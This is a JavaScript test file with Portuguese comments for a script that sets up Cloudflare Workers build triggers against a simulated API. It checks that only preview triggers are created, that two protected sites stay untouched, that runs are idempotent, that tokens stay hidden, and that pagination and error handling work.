// Testes do ligar-builds.mjs com a API da Cloudflare simulada (fetch falso).
// Nenhum teste fala com a rede.
//
// Os testes de comportamento usam a configuração pequena e fixa abaixo (CFG).
// O sites.exemplo.json (sites fictícios) aparece nos primeiros testes, e ali
// toda contagem sai do próprio arquivo. A lista real fica fora do git e é
// conferida à parte, na máquina (scripts/ligar-builds.md).
import assert from "node:assert/strict";
import { readFileSync } from "node:fs";
import { test } from "node:test";
import { fileURLToPath } from "node:url";
import {
  COMANDOS_ACEITOS,
  conferirFormato,
  executar,
  gatilhosDesejados,
  NUNCA_TOCAR,
  pastaRaizValida,
  validarConfig,
} from "./ligar-builds.mjs";

const CAMINHO_EXEMPLO = new URL("../sites.exemplo.json", import.meta.url);
const EXEMPLO = JSON.parse(readFileSync(CAMINHO_EXEMPLO, "utf8"));

const site = (repo, repo_id, extra = {}) => ({
  repo,
  repo_id,
  worker: repo,
  worker_confirmado: true,
  tipo: "A",
  lote: 1,
  pasta_raiz: "/",
  comando_build: "",
  comando_producao: "npx wrangler deploy",
  comando_previa: "npx wrangler versions upload",
  ...extra,
});

// 5 sites: 3 no lote 1 e 2 no lote 2; um de cada tipo; um com Worker de nome
// diferente do repositório; um com nome de Worker não confirmado.
const CFG = {
  provedor: { tipo: "github", conta_id: "7000", conta_nome: "org-teste" },
  branch_producao: "main",
  referencia_formato: "veredascafe",
  sites: [
    site("alfa", "101"),
    site("beta", "102", { tipo: "B", worker: "beta-worker" }),
    site("gama", "103", { tipo: "C", comando_build: "npx opennextjs-cloudflare build" }),
    site("delta", "104", { tipo: "D", lote: 2, comando_build: COMANDOS_ACEITOS.comando_build[2] }),
    site("epsilon", "105", { lote: 2, worker_confirmado: false }),
  ],
};
const LOTE_1 = ["alfa", "beta-worker", "gama"];

const TOKEN = "token-falso-de-teste-nao-e-segredo";
const CONTA = "0123456789abcdef0123456789abcdef";
const ENV = { CLOUDFLARE_API_TOKEN: TOKEN, CLOUDFLARE_ACCOUNT_ID: CONTA };

// Conta simulada: guarda Workers, tokens de build, ligações e gatilhos em memória.
// `responder` deixa um teste trocar a resposta de uma chamada (para simular erro).
function contaFalsa({ cfg = CFG, workers, tokens, referencia = true, responder, porPagina = 50 } = {}) {
  const nomes = workers ?? [...cfg.sites.map((s) => s.worker), ...NUNCA_TOCAR];
  const estado = {
    scripts: nomes.map((id) => ({ id, tag: `tag-${id}` })),
    tokens: tokens ?? [{ build_token_uuid: "bt-1", build_token_name: "Token do painel" }],
    conexoes: [],
    gatilhos: [],
    chamadas: [],
  };
  if (referencia) {
    estado.gatilhos.push({
      trigger_uuid: "g-vitor",
      external_script_id: "tag-veredascafe",
      branch_includes: ["main"],
      branch_excludes: [],
      build_command: "npx opennextjs-cloudflare build",
      deploy_command: "npx wrangler deploy",
      root_directory: "/",
      path_includes: ["*"],
      path_excludes: [],
      repo_connection: {
        provider_type: "github",
        provider_account_id: cfg.provedor.conta_id,
        repo_id: "999000111",
        repo_name: "veredascafe",
      },
    });
  }
  const resposta = (status, json) => new Response(JSON.stringify(json), { status });
  const ok = (result, extra = {}) => resposta(200, { success: true, errors: [], messages: [], result, ...extra });
  const erro = (status, code, message) => resposta(status, { success: false, errors: [{ code, message }] });
  // Como a API: o gatilho listado traz a ligação do repositório por extenso.
  const comLigacao = (g) => {
    if (g.repo_connection || !g.repo_connection_uuid) return g;
    const c = estado.conexoes.find((x) => x.repo_connection_uuid === g.repo_connection_uuid);
    return { ...g, repo_connection: c };
  };
  const fetch = async (url, init = {}) => {
    const metodo = init.method ?? "GET";
    const u = new URL(url);
    const caminho = u.pathname.replace(`/client/v4/accounts/${CONTA}`, "");
    const corpo = init.body ? JSON.parse(init.body) : undefined;
    estado.chamadas.push({ metodo, caminho, corpo, url, autorizacao: init.headers?.Authorization });
    if (init.headers?.Authorization !== `Bearer ${TOKEN}`) return erro(403, 10000, "Authentication error");
    const trocada = responder?.({ metodo, caminho, corpo, erro });
    if (trocada) return trocada;
    if (metodo === "GET" && caminho === "/workers/scripts") return ok(estado.scripts);
    if (metodo === "GET" && caminho === "/builds/tokens") {
      // Paginado como a API: devolve só a página pedida.
      const pagina = Number(u.searchParams.get("page") ?? 1);
      const total_pages = Math.max(1, Math.ceil(estado.tokens.length / porPagina));
      const fatia = estado.tokens.slice((pagina - 1) * porPagina, pagina * porPagina);
      return ok(fatia, { result_info: { page: pagina, total_pages } });
    }
    if (metodo === "POST" && caminho === "/builds/tokens") {
      const t = { build_token_uuid: `bt-${estado.tokens.length + 1}`, build_token_name: corpo.build_token_name };
      estado.tokens.push(t);
      return ok(t);
    }
    const m = caminho.match(/^\/builds\/workers\/([^/]+)\/triggers$/);
    if (metodo === "GET" && m) {
      return ok(estado.gatilhos.filter((g) => g.external_script_id === m[1]).map(comLigacao));
    }
    if (metodo === "PUT" && caminho === "/builds/repos/connections") {
      let c = estado.conexoes.find((x) => x.repo_id === corpo.repo_id);
      if (!c) {
        c = { ...corpo, repo_connection_uuid: `rc-${estado.conexoes.length + 1}` };
        estado.conexoes.push(c);
      }
      return ok(c);
    }
    if (metodo === "POST" && caminho === "/builds/triggers") {
      const g = { ...corpo, trigger_uuid: `g-${estado.gatilhos.length + 1}` };
      estado.gatilhos.push(g);
      return ok(g);
    }
    return erro(404, 404, "rota não simulada");
  };
  const escritas = () => estado.chamadas.filter((c) => c.metodo !== "GET");
  const gatilhosDe = (worker) => estado.gatilhos.filter((g) => g.external_script_id === `tag-${worker}`);
  // Um gatilho feito à mão no painel, igual ao de produção do site salvo o que vier em `extra`.
  // `previaManual` faz um igual ao de prévia.
  const porGatilhoManual = (s, extra = {}) => {
    const g = {
      trigger_uuid: `g-manual-${estado.gatilhos.length + 1}`,
      trigger_name: "Feito no painel",
      external_script_id: `tag-${s.worker}`,
      branch_includes: ["main"],
      branch_excludes: [],
      build_command: s.comando_build,
      deploy_command: s.comando_producao,
      root_directory: s.pasta_raiz,
      path_includes: ["*"],
      path_excludes: [],
      repo_connection: {
        provider_type: "github",
        provider_account_id: cfg.provedor.conta_id,
        repo_id: s.repo_id,
        repo_name: s.repo,
      },
      ...extra,
    };
    estado.gatilhos.push(g);
    return g;
  };
  const previaManual = (s, extra = {}) =>
    porGatilhoManual(s, {
      branch_includes: ["*"],
      branch_excludes: [cfg.branch_producao],
      deploy_command: s.comando_previa,
      ...extra,
    });
  return { estado, fetch, escritas, gatilhosDe, porGatilhoManual, previaManual };
}

// Roda o script com a configuração de teste. `cfg: null` lê o arquivo de verdade
// (o teste passa --sites-json). As esperas das novas tentativas não dormem:
// ficam anotadas em `esperas`.
async function rodar(argv, { env = ENV, conta = contaFalsa(), cfg = CFG, lerArquivo } = {}) {
  const linhas = [];
  const esperas = [];
  const ler = lerArquivo ?? (cfg ? () => JSON.stringify(cfg) : undefined);
  const codigo = await executar({
    argv,
    env,
    fetch: conta.fetch,
    saida: (l) => linhas.push(l),
    esperar: async (ms) => {
      esperas.push(ms);
    },
    ...(ler ? { lerArquivo: ler } : {}),
  });
  return { codigo, texto: linhas.join("\n"), linhas, conta, esperas };
}

const contar = (texto, trecho) => texto.split(trecho).length - 1;
const ALFA = CFG.sites[0];
const APLICAR_ALFA = ["--aplicar", "--site", "alfa"];
const PREVIA = "- prévia (outras branches):";
const PRODUCAO = "- produção (branch main):";

// ---------------------------------------------------------------------------
// O sites.exemplo.json: validação e contagens tiradas do próprio arquivo.
// ---------------------------------------------------------------------------

test("sites.exemplo.json: válido, pequeno, sem os dois do Vitor", () => {
  const n = EXEMPLO.sites.length;
  assert.deepEqual(validarConfig(EXEMPLO), []);
  assert.ok(n >= 2 && n <= 3);
  for (const proibido of NUNCA_TOCAR) {
    assert.ok(!EXEMPLO.sites.some((s) => s.repo === proibido || s.worker === proibido));
  }
  assert.deepEqual(NUNCA_TOCAR, ["veredascafe", "cafeluziania"]);
});

test("sites.exemplo.json: a simulação sem token lista todos os Workers, sem chamar a API", async () => {
  const n = EXEMPLO.sites.length;
  const r = await rodar(["--sites-json", fileURLToPath(CAMINHO_EXEMPLO)], { env: {}, cfg: null });
  assert.equal(r.codigo, 0);
  assert.equal(r.conta.estado.chamadas.length, 0);
  for (const s of EXEMPLO.sites) assert.ok(r.texto.includes(`${s.repo} -> Worker ${s.worker}`), s.repo);
  assert.equal(contar(r.texto, " -> Worker "), n);
  assert.equal(contar(r.texto, PREVIA), n);
  assert.equal(contar(r.texto, PRODUCAO), 0);
  assert.ok(r.texto.includes(`${n} Workers, ${n} gatilhos no plano`));
});

test("sem --sites-json e sem sites.json no disco: erro que aponta o modelo, sem chamada", async () => {
  const r = await rodar([], {
    lerArquivo: () => {
      throw Object.assign(new Error("ENOENT: no such file or directory"), { code: "ENOENT" });
    },
  });
  assert.equal(r.codigo, 1);
  assert.match(r.texto, /sites\.json \(ENOENT\)\. O sites\.json fica fora do git; aponte o arquivo com --sites-json/);
  assert.equal(r.conta.estado.chamadas.length, 0);
});

test("um site novo e válido não quebra nada: as contagens saem da lista", async () => {
  const maior = { ...CFG, sites: [...CFG.sites, site("cliente-novo", "424242", { lote: 1 })] };
  assert.deepEqual(validarConfig(maior), []);
  const r = await rodar([], { env: {}, cfg: maior });
  assert.equal(r.codigo, 0);
  assert.equal(contar(r.texto, " -> Worker "), CFG.sites.length + 1);
  assert.ok(r.texto.includes(`${CFG.sites.length + 1} Workers, ${CFG.sites.length + 1} gatilhos no plano`));
});

// ---------------------------------------------------------------------------
// Comportamento, com a configuração pequena.
// ---------------------------------------------------------------------------

const N = CFG.sites.length;

test("gatilhos desejados: a prévia cobre as outras branches; o de produção só serve para reconhecer", () => {
  const [producao, previa] = gatilhosDesejados(CFG.sites[2], "main");
  assert.deepEqual(producao.corpo.branch_includes, ["main"]);
  assert.deepEqual(producao.corpo.branch_excludes, []);
  assert.equal(producao.corpo.deploy_command, "npx wrangler deploy");
  assert.deepEqual(previa.corpo.branch_includes, ["*"]);
  assert.deepEqual(previa.corpo.branch_excludes, ["main"]);
  assert.equal(previa.corpo.deploy_command, "npx wrangler versions upload");
  assert.equal(previa.corpo.build_command, "npx opennextjs-cloudflare build");
});

test("simulação sem token: lista os Workers e só o gatilho de prévia, sem chamar a API", async () => {
  const r = await rodar([], { env: {} });
  assert.equal(r.codigo, 0);
  assert.equal(r.conta.estado.chamadas.length, 0);
  assert.match(r.texto, /MODO: SIMULAÇÃO/);
  assert.ok(r.texto.includes("beta -> Worker beta-worker"));
  assert.equal(contar(r.texto, " -> Worker "), N);
  assert.equal(contar(r.texto, PREVIA), N);
  assert.equal(contar(r.texto, PRODUCAO), 0);
  assert.ok(r.texto.includes(`${N} Workers, ${N} gatilhos no plano`));
  assert.equal(contar(r.texto, "[nome do Worker não confirmado pelo código]"), 1);
});

test("simulação com token: só a prévia de cada Worker, com zero chamada de escrita", async () => {
  const r = await rodar([]);
  assert.equal(r.codigo, 0);
  assert.equal(contar(r.texto, " -> Worker "), N);
  assert.equal(contar(r.texto, `${PREVIA} FALTA. Seria criado`), N);
  assert.equal(contar(r.texto, PRODUCAO), 0);
  assert.equal(contar(r.texto, "publicação: npx wrangler deploy"), 0);
  assert.equal(contar(r.texto, "publicação: npx wrangler versions upload"), N);
  assert.equal(contar(r.texto, "build: npx opennextjs-cloudflare build"), 1);
  assert.ok(r.texto.includes(`${N} seriam criados`));
  assert.match(r.texto, /nenhuma escrita foi feita/);
  assert.ok(r.conta.estado.chamadas.length > N);
  assert.deepEqual(r.conta.escritas(), []);
  assert.equal(r.conta.estado.gatilhos.length, 1); // só o do Vitor, que já existia
});

test("--aplicar duas vezes no mesmo site não duplica gatilho", async () => {
  const conta = contaFalsa();

  const primeira = await rodar(APLICAR_ALFA, { conta });
  assert.equal(primeira.codigo, 0);
  assert.equal(conta.gatilhosDe("alfa").length, 1);
  assert.deepEqual(
    conta.escritas().map((c) => `${c.metodo} ${c.caminho}`),
    ["PUT /builds/repos/connections", "POST /builds/triggers"],
  );
  assert.equal(contar(primeira.texto, "CRIADO"), 1);

  const antes = conta.escritas().length;
  const segunda = await rodar(APLICAR_ALFA, { conta });
  assert.equal(segunda.codigo, 0);
  assert.equal(conta.escritas().length, antes, "a segunda rodada não pode escrever nada");
  assert.equal(conta.gatilhosDe("alfa").length, 1);
  assert.equal(conta.estado.conexoes.length, 1);
  assert.equal(contar(segunda.texto, "já existe, igual. Nada a fazer"), 1);
  assert.equal(contar(segunda.texto, "CRIADO"), 0);

  const terceira = await rodar([], { conta });
  assert.ok(terceira.texto.includes(`1 gatilhos de prévia já existiam, ${N - 1} seriam criados`));
});

test("o gatilho criado leva a tag do Worker, a ligação do repositório e o token de build", async () => {
  const conta = contaFalsa();
  await rodar(["--aplicar", "--site", "beta", "--gatilho", "previa"], { conta });
  const [put, post] = conta.escritas();
  assert.deepEqual(put.corpo, {
    provider_type: "github",
    provider_account_id: "7000",
    provider_account_name: "org-teste",
    repo_id: "102",
    repo_name: "beta",
  });
  assert.deepEqual(post.corpo, {
    trigger_name: "Previa (outras branches)",
    build_command: "",
    deploy_command: "npx wrangler versions upload",
    root_directory: "/",
    branch_includes: ["*"],
    branch_excludes: ["main"],
    path_includes: ["*"],
    path_excludes: [],
    external_script_id: "tag-beta-worker",
    build_token_uuid: "bt-1",
    repo_connection_uuid: "rc-1",
  });
});

test("lote inteiro: só gatilhos de prévia; nenhum de produção é criado, com ou sem --gatilho previa", async () => {
  for (const extra of [[], ["--gatilho", "previa"]]) {
    const conta = contaFalsa();
    const r = await rodar(["--aplicar", "--lote", "1", ...extra], { conta });
    assert.equal(r.codigo, 0);
    const criados = conta.estado.gatilhos.filter((g) => g.trigger_uuid !== "g-vitor");
    assert.equal(criados.length, LOTE_1.length);
    for (const g of criados) {
      assert.deepEqual(g.branch_includes, ["*"]);
      assert.deepEqual(g.branch_excludes, ["main"]);
      assert.equal(g.deploy_command, "npx wrangler versions upload");
    }
    assert.deepEqual(criados.map((g) => g.external_script_id).sort(), LOTE_1.map((n) => `tag-${n}`).sort());
    assert.ok(!r.texto.includes("produção (branch main):"));
    for (const c of conta.escritas()) assert.ok(!JSON.stringify(c.corpo).includes("wrangler deploy"));
  }
});

test("gatilho de produção está bloqueado: --gatilho producao e todos são recusados sem chamar a API", async () => {
  const casos = [
    ["--aplicar", "--site", "alfa", "--gatilho", "producao"],
    ["--aplicar", "--lote", "1", "--gatilho", "producao"],
    ["--aplicar", "--lote", "1", "--gatilho", "todos"],
    ["--gatilho", "todos"],
    ["--site", "alfa", "--gatilho", "producao"],
  ];
  for (const argv of casos) {
    const r = await rodar(argv);
    assert.equal(r.codigo, 1, argv.join(" "));
    assert.match(r.texto, /está bloqueado nesta versão: o gatilho de produção \(main\) só entra com liberação do dono/);
    assert.equal(r.conta.estado.chamadas.length, 0, argv.join(" "));
  }
});

test("Veredas e Café Luziânia: recusados pelo filtro e pelo sites.json, e nunca recebem escrita", async () => {
  for (const nome of NUNCA_TOCAR) {
    const r = await rodar(["--aplicar", "--site", nome]);
    assert.equal(r.codigo, 1);
    assert.match(r.texto, /nunca é tocado/);
    assert.equal(r.conta.estado.chamadas.length, 0);
  }
  const comVitor = { ...CFG, sites: [...CFG.sites, site("veredascafe", "1")] };
  const r = await rodar([], { cfg: comVitor });
  assert.equal(r.codigo, 1);
  assert.match(r.texto, /nunca é tocado/);
  assert.equal(r.conta.estado.chamadas.length, 0);

  const conta = contaFalsa();
  for (const lote of [1, 2]) {
    await rodar(["--aplicar", "--lote", String(lote)], { conta });
  }
  assert.equal(conta.estado.gatilhos.length, 1 + N);
  assert.equal(conta.gatilhosDe("veredascafe").length, 1);
  assert.equal(conta.gatilhosDe("cafeluziania").length, 0);
  for (const c of conta.escritas()) {
    const alvo = JSON.stringify(c.corpo);
    assert.ok(!alvo.includes("veredascafe") && !alvo.includes("cafeluziania"));
  }
});

test("uso errado é recusado sem chamar a API", async () => {
  const casos = [
    [["--aplicar"], ENV, /exige --site ou --lote/],
    [["--aplicar", "--gatilho", "previa"], ENV, /exige --site ou --lote/],
    [["--aplicar", "--site", "alfa"], {}, /CLOUDFLARE_API_TOKEN/],
    [["--site", "nao-existe"], ENV, /não está no sites.json/],
    [["--apply"], ENV, /opção desconhecida/],
    [["--gatilho", "tudo"], ENV, /aceita só previa/],
    [["--lote", "99"], ENV, /nenhum site com esse filtro/],
  ];
  for (const [argv, env, esperado] of casos) {
    const r = await rodar(argv, { env });
    assert.equal(r.codigo, 1, argv.join(" "));
    assert.match(r.texto, esperado);
    assert.equal(r.conta.estado.chamadas.length, 0, argv.join(" "));
  }
});

test("o token nunca aparece na saída, nem em erro da API", async () => {
  const sim = await rodar([]);
  assert.ok(!sim.texto.includes(TOKEN));
  const apl = await rodar(["--aplicar", "--lote", "1"]);
  assert.ok(!apl.texto.includes(TOKEN));
  assert.ok(apl.conta.estado.chamadas.every((c) => c.autorizacao === `Bearer ${TOKEN}`));

  const recusado = await rodar([], { env: { ...ENV, CLOUDFLARE_API_TOKEN: "outro-token-errado" } });
  assert.equal(recusado.codigo, 1);
  assert.ok(!recusado.texto.includes("outro-token-errado"));
  assert.match(recusado.texto, /Authentication error/);
});

test("Worker que ainda não existe na conta: avisa, não escreve e sai com pendência", async () => {
  const conta = contaFalsa({ workers: ["alfa", "beta-worker", ...NUNCA_TOCAR] });
  const r = await rodar(["--aplicar", "--lote", "1"], { conta });
  assert.equal(r.codigo, 2);
  assert.match(r.texto, /gama: Worker gama não existe na conta/);
  assert.equal(conta.estado.gatilhos.length, 1 + 2);
  assert.equal(conta.gatilhosDe("gama").length, 0);
});

test("identificadores do GitHub em formato diferente do da conta: para antes de escrever", async () => {
  const conta = contaFalsa();
  conta.estado.gatilhos[0].repo_connection.provider_account_id = "org-teste";
  conta.estado.gatilhos[0].repo_connection.repo_id = "veredascafe";
  const r = await rodar(APLICAR_ALFA, { conta });
  assert.equal(r.codigo, 1);
  assert.match(r.texto, /não batem com os da conta/);
  assert.deepEqual(conta.escritas(), []);
});

test("sem gatilho de referência: só aplica com --pular-conferencia", async () => {
  const conta = contaFalsa({ referencia: false });
  const r = await rodar(APLICAR_ALFA, { conta });
  assert.equal(r.codigo, 1);
  assert.match(r.texto, /--pular-conferencia/);
  assert.deepEqual(conta.escritas(), []);
  const r2 = await rodar([...APLICAR_ALFA, "--pular-conferencia"], { conta });
  assert.equal(r2.codigo, 0);
  assert.equal(conta.gatilhosDe("alfa").length, 1);
});

test("token de build: usa o que existe; sem nenhum, só cria com id e segredo no ambiente", async () => {
  const args = APLICAR_ALFA;
  const semToken = contaFalsa({ tokens: [] });
  const r = await rodar(args, { conta: semToken });
  assert.equal(r.codigo, 1);
  assert.match(r.texto, /não tem token de build/);
  assert.deepEqual(semToken.escritas(), []);

  const segredo = "segredo-falso-de-teste";
  const r2 = await rodar(args, {
    conta: semToken,
    env: { ...ENV, CLOUDFLARE_BUILD_TOKEN_ID: "id-1", CLOUDFLARE_BUILD_TOKEN_SECRET: segredo },
  });
  assert.equal(r2.codigo, 0);
  assert.ok(!r2.texto.includes(segredo));
  assert.equal(semToken.escritas()[0].caminho, "/builds/tokens");
  assert.equal(semToken.gatilhosDe("alfa")[0].build_token_uuid, "bt-1");

  const dois = contaFalsa({
    tokens: [
      { build_token_uuid: "bt-a", build_token_name: "A" },
      { build_token_uuid: "bt-b", build_token_name: "B" },
    ],
  });
  const r3 = await rodar(args, { conta: dois });
  assert.equal(r3.codigo, 1);
  assert.match(r3.texto, /CLOUDFLARE_BUILD_TOKEN_NAME/);
  const r4 = await rodar(args, { conta: dois, env: { ...ENV, CLOUDFLARE_BUILD_TOKEN_NAME: "B" } });
  assert.equal(r4.codigo, 0);
  assert.equal(dois.gatilhosDe("alfa")[0].build_token_uuid, "bt-b");
});

// ---------------------------------------------------------------------------
// Itens 3 e 4: gatilho que já existe. Regra: se algum gatilho do Worker não bate
// com um dos dois esperados, nada é escrito nesse Worker, ele vira pendência e
// a saída é 2.
// ---------------------------------------------------------------------------

async function esperaWorkerIntocado(conta, argv = APLICAR_ALFA) {
  const antes = conta.gatilhosDe("alfa").length;
  const r = await rodar(argv, { conta });
  assert.equal(r.codigo, 2);
  assert.deepEqual(conta.escritas(), [], "não pode haver escrita");
  assert.equal(conta.gatilhosDe("alfa").length, antes);
  assert.match(r.texto, /DIFERENTE do sites.json. Não mexo/);
  assert.match(r.texto, /Pendências:\n {2}- alfa: gatilho "Feito no painel" não bate com o sites.json/);
  assert.equal(contar(r.texto, "CRIADO"), 0);
  return r;
}

test('item 3: gatilho com branch_includes ["*"] feito no painel vira pendência e nada é criado por cima', async () => {
  const conta = contaFalsa();
  conta.porGatilhoManual(ALFA, { branch_includes: ["*"], branch_excludes: [] });
  const r = await esperaWorkerIntocado(conta);
  assert.match(r.texto, /branch_includes: na conta \["\*"\]/);
  assert.equal(contar(r.texto, "FALTA, mas não crio"), 1);
});

test("item 3: num lote, só o Worker com o gatilho estranho fica intocado; a saída é 2", async () => {
  const conta = contaFalsa();
  conta.porGatilhoManual(ALFA, { branch_includes: ["*"], branch_excludes: [] });
  const r = await rodar(["--aplicar", "--lote", "1"], { conta });
  assert.equal(r.codigo, 2);
  assert.equal(conta.gatilhosDe("alfa").length, 1);
  assert.equal(conta.gatilhosDe("beta-worker").length, 1);
  assert.equal(conta.gatilhosDe("gama").length, 1);
  for (const c of conta.escritas()) assert.ok(!JSON.stringify(c.corpo).includes("tag-alfa"));
});

// Cada campo da comparação, um por vez: muda só ele num gatilho igual ao de
// prévia e o gatilho deixa de passar como "já existe, igual".
test("item 4: a comparação olha comandos, pasta, branches, caminhos, repositório e conta do GitHub", async () => {
  const outra = { provider_type: "github", repo_name: "alfa" };
  const casos = [
    [{ build_command: "npm run build" }, /build_command: na conta "npm run build", no sites.json ""/],
    [{ deploy_command: "npx wrangler deploy" }, /deploy_command: na conta "npx wrangler deploy"/],
    [{ root_directory: "site" }, /root_directory: na conta "site", no sites.json "\/"/],
    [{ branch_includes: ["develop"] }, /branch_includes: na conta \["develop"\], no sites.json \["\*"\]/],
    [{ branch_excludes: [] }, /branch_excludes: na conta \[\], no sites.json \["main"\]/],
    [{ branch_excludes: ["main", "homolog"] }, /branch_excludes: na conta \["main","homolog"\]/],
    [{ path_includes: ["docs/*"] }, /path_includes: na conta \["docs\/\*"\], no sites.json \["\*"\]/],
    [{ path_excludes: ["*.md"] }, /path_excludes: na conta \["\*\.md"\], no sites.json \[\]/],
    [
      { repo_connection: { ...outra, provider_account_id: "7000", repo_id: "102" } },
      /repo_id: na conta "102", no sites.json "101"/,
    ],
    [
      { repo_connection: { ...outra, provider_account_id: "8888", repo_id: "101" } },
      /provider_account_id: na conta "8888", no sites.json "7000"/,
    ],
    [{ repo_connection: undefined }, /repo_connection: a conta não informou/],
  ];
  for (const [extra, esperado] of casos) {
    const conta = contaFalsa();
    conta.previaManual(ALFA, extra);
    const r = await esperaWorkerIntocado(conta);
    assert.ok(!r.texto.includes("já existe, igual"), JSON.stringify(extra));
    assert.match(r.texto, esperado);
  }
});

test("item 4: prévia igual feita no painel é reconhecida (ordem das listas e repo_id numérico não importam)", async () => {
  const conta = contaFalsa();
  conta.previaManual(ALFA, {
    repo_connection: { provider_type: "github", provider_account_id: 7000, repo_id: 101, repo_name: "alfa" },
  });
  const r = await rodar(APLICAR_ALFA, { conta });
  assert.equal(r.codigo, 0);
  assert.equal(contar(r.texto, "já existe, igual. Nada a fazer"), 1);
  assert.deepEqual(conta.escritas(), []);
  assert.equal(conta.gatilhosDe("alfa").length, 1);
});

test("item 4: gatilho de produção igual ao esperado é reconhecido e não é alterado; só a prévia é criada", async () => {
  const conta = contaFalsa();
  const producao = conta.porGatilhoManual(ALFA);
  const copia = structuredClone(producao);
  const r = await rodar(APLICAR_ALFA, { conta });
  assert.equal(r.codigo, 0);
  assert.equal(contar(r.texto, `${PRODUCAO} já existe, igual. Não é criado nem alterado por este script`), 1);
  assert.equal(contar(r.texto, "CRIADO"), 1);
  assert.equal(conta.gatilhosDe("alfa").length, 2);
  assert.deepEqual(conta.gatilhosDe("alfa")[0], copia);
  assert.deepEqual(conta.gatilhosDe("alfa")[1].branch_excludes, ["main"]);
});

test("item 4: gatilho de produção com comando diferente trava o Worker inteiro (nem a prévia é criada)", async () => {
  const conta = contaFalsa();
  conta.porGatilhoManual(ALFA, { deploy_command: "npx wrangler deploy --minify" });
  const r = await esperaWorkerIntocado(conta);
  assert.match(r.texto, /deploy_command: na conta "npx wrangler deploy --minify"/);
  assert.equal(conta.gatilhosDe("alfa")[0].deploy_command, "npx wrangler deploy --minify");
});

test("item 4: a simulação também acusa o gatilho estranho e sai com pendência", async () => {
  const conta = contaFalsa();
  conta.porGatilhoManual(ALFA, { branch_includes: ["*"], branch_excludes: [] });
  const r = await rodar(["--site", "alfa"], { conta });
  assert.equal(r.codigo, 2);
  assert.ok(!r.texto.includes("Seria criado"));
  assert.match(r.texto, /0 seriam criados, 1 diferentes \(1 não criados por isso\)/);
});

test("item 4: dois gatilhos iguais no mesmo Worker viram pendência", async () => {
  const conta = contaFalsa();
  conta.previaManual(ALFA);
  conta.previaManual(ALFA);
  const r = await esperaWorkerIntocado(conta);
  assert.match(r.texto, /repetido/);
});

test("item 4: gatilho apagado (deleted_on) é ignorado, seja estranho ou igual", async () => {
  const estranho = contaFalsa();
  estranho.porGatilhoManual(ALFA, { branch_includes: ["*"], deleted_on: "2026-11-01T10:00:00Z" });
  const r = await rodar(APLICAR_ALFA, { conta: estranho });
  assert.equal(r.codigo, 0);
  assert.equal(contar(r.texto, "CRIADO"), 1);
  assert.equal(estranho.gatilhosDe("alfa").filter((g) => !g.deleted_on).length, 1);

  // Uma prévia igual, mas apagada, não conta como "já existe": a nova é criada.
  const igual = contaFalsa();
  igual.previaManual(ALFA, { deleted_on: "2026-11-01T10:00:00Z" });
  const r2 = await rodar(APLICAR_ALFA, { conta: igual });
  assert.equal(r2.codigo, 0);
  assert.ok(!r2.texto.includes("já existe, igual"));
  assert.equal(contar(r2.texto, "CRIADO"), 1);
});

// ---------------------------------------------------------------------------
// Item 4: paginação e status HTTP de erro.
// ---------------------------------------------------------------------------

test("paginação: o token de build que está na terceira página é achado", async () => {
  const tokens = Array.from({ length: 5 }, (_, k) => ({ build_token_uuid: `bt-${k}`, build_token_name: `T${k}` }));
  const conta = contaFalsa({ tokens, porPagina: 2 });
  const r = await rodar(APLICAR_ALFA, { conta, env: { ...ENV, CLOUDFLARE_BUILD_TOKEN_NAME: "T4" } });
  assert.equal(r.codigo, 0);
  const paginas = conta.estado.chamadas.filter((c) => c.caminho === "/builds/tokens").map((c) => new URL(c.url).search);
  assert.deepEqual(paginas, ["?page=1&per_page=50", "?page=2&per_page=50", "?page=3&per_page=50"]);
  assert.equal(conta.gatilhosDe("alfa")[0].build_token_uuid, "bt-4");

  // Sem escolher pelo nome, os 5 tokens (somando as páginas) são contados.
  const r2 = await rodar(APLICAR_ALFA, { conta: contaFalsa({ tokens, porPagina: 2 }) });
  assert.equal(r2.codigo, 1);
  assert.match(r2.texto, /há 5 tokens de build/);
});

test("paginação: erro numa página do meio para tudo, sem escrita", async () => {
  const tokens = Array.from({ length: 5 }, (_, k) => ({ build_token_uuid: `bt-${k}`, build_token_name: `T${k}` }));
  const conta = contaFalsa({
    tokens,
    porPagina: 2,
    responder: ({ caminho, erro }) =>
      caminho === "/builds/tokens" && conta.estado.chamadas.at(-1).url.includes("page=2")
        ? erro(403, 10000, "Forbidden")
        : undefined,
  });
  const r = await rodar(APLICAR_ALFA, { conta });
  assert.equal(r.codigo, 1);
  assert.match(r.texto, /ERRO: API GET \/builds\/tokens\?page=2&per_page=50: HTTP 403 \(10000 Forbidden\)/);
  assert.deepEqual(conta.escritas(), []);
});

test("status HTTP de erro: 400, 401, 403 e 404 param na hora, sem nova tentativa e sem escrita", async () => {
  for (const status of [400, 401, 403, 404]) {
    const conta = contaFalsa({
      responder: ({ caminho, erro }) => (caminho === "/workers/scripts" ? erro(status, 1234, "recusado") : undefined),
    });
    const r = await rodar(APLICAR_ALFA, { conta });
    assert.equal(r.codigo, 1, String(status));
    assert.ok(r.texto.includes(`ERRO: API GET /workers/scripts: HTTP ${status} (1234 recusado)`), String(status));
    assert.equal(conta.estado.chamadas.length, 1, String(status));
    assert.deepEqual(r.esperas, []);
  }
});

test("status HTTP de erro: 200 com success false e resposta sem JSON também são erro", async () => {
  const falso = contaFalsa({
    responder: ({ caminho }) =>
      caminho === "/workers/scripts"
        ? new Response(JSON.stringify({ success: false, errors: [{ code: 7, message: "falhou" }] }), { status: 200 })
        : undefined,
  });
  const r = await rodar(APLICAR_ALFA, { conta: falso });
  assert.equal(r.codigo, 1);
  assert.match(r.texto, /HTTP 200 \(7 falhou\)/);
  assert.deepEqual(falso.escritas(), []);

  const html = contaFalsa({
    responder: ({ caminho }) =>
      caminho === "/workers/scripts" ? new Response("<html>bloqueado</html>", { status: 200 }) : undefined,
  });
  const r2 = await rodar(APLICAR_ALFA, { conta: html });
  assert.equal(r2.codigo, 1);
  assert.match(r2.texto, /ERRO: API GET \/workers\/scripts: HTTP 200$/m);
  assert.deepEqual(html.escritas(), []);
});

test("status HTTP de erro na escrita: para no primeiro erro e não cria o gatilho", async () => {
  const conta = contaFalsa({
    responder: ({ metodo, caminho, erro }) =>
      metodo === "PUT" && caminho === "/builds/repos/connections" ? erro(403, 10000, "sem permissão") : undefined,
  });
  const r = await rodar(["--aplicar", "--lote", "1"], { conta });
  assert.equal(r.codigo, 1);
  assert.match(r.texto, /ERRO: API PUT \/builds\/repos\/connections: HTTP 403/);
  assert.match(r.texto, /O que já foi criado continua criado/);
  assert.equal(conta.estado.gatilhos.length, 1);
  assert.equal(conta.escritas().length, 1);
});

